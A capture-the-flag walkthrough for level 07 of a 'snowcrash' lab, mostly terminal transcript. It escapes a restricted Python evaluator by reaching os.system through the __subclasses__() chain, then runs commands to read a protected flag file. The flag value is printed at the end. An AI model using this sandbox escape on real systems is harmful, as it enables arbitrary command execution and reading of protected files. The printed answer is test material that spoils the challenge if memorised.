# LEVEL07

```bash
level07@snowcrash:~$ ll
Validator: name 'll' is not defined
level07@snowcrash:~$ clear
Validator: name 'clear' is not defined
level07@snowcrash:~$ 1+1
2
```

## 1. Try to use open and system command

```bash
level07@snowcrash:~$ open('README')
Validator: name 'open' is not defined
level07@snowcrash:~$ __import__('os').system('id')
Validator: name '__import__' is not defined
```

## 2. Inspect the subclass which is already loaded

```bash
level07@snowcrash:~$ ().__class__
<class 'tuple'>
level07@snowcrash:~$ ().__class__.__base__
<class 'object'>
level07@snowcrash:~$ ().__class__.__base__.__subclasses__()
...
, <class 'os._wrap_close'>,
...
level07@snowcrash:~$ list(enumerate(().__class__.__base__.__subclasses__()))
...
, (155, <class 'os._wrap_close'>), 
...
```

## 3. Find the key

```bash
level07@snowcrash:~$ ().__class__.__base__.__subclasses__()[155].__init__.__globals__['system']('id')
uid=2007(flag07) gid=1010(level07) groups=1010(level07),1001(levelgroup)
0
level07@snowcrash:~$ ().__class__.__base__.__subclasses__()[155].__init__.__globals__['system']('ls -al /home/flag07')   
total 24
drwxr-x---  2 flag07 flag07 4096 Jun  9  2026 .
drwxr-xr-x 37 root   root   4096 Jun  9  2026 ..
-rw-r--r--  1 flag07 flag07  220 Mar 31  2024 .bash_logout
-rw-r--r--  1 flag07 flag07 3771 Mar 31  2024 .bashrc
-r--------  1 flag07 flag07   26 Jun  9  2026 .flag
-rw-r--r--  1 flag07 flag07  807 Mar 31  2024 .profile
0
level07@snowcrash:~$ ().__class__.__base__.__subclasses__()[155].__init__.__globals__['system']('cat /home/flag07/.flag')
fiumuikeil8rung8ahcuiperb
0
```
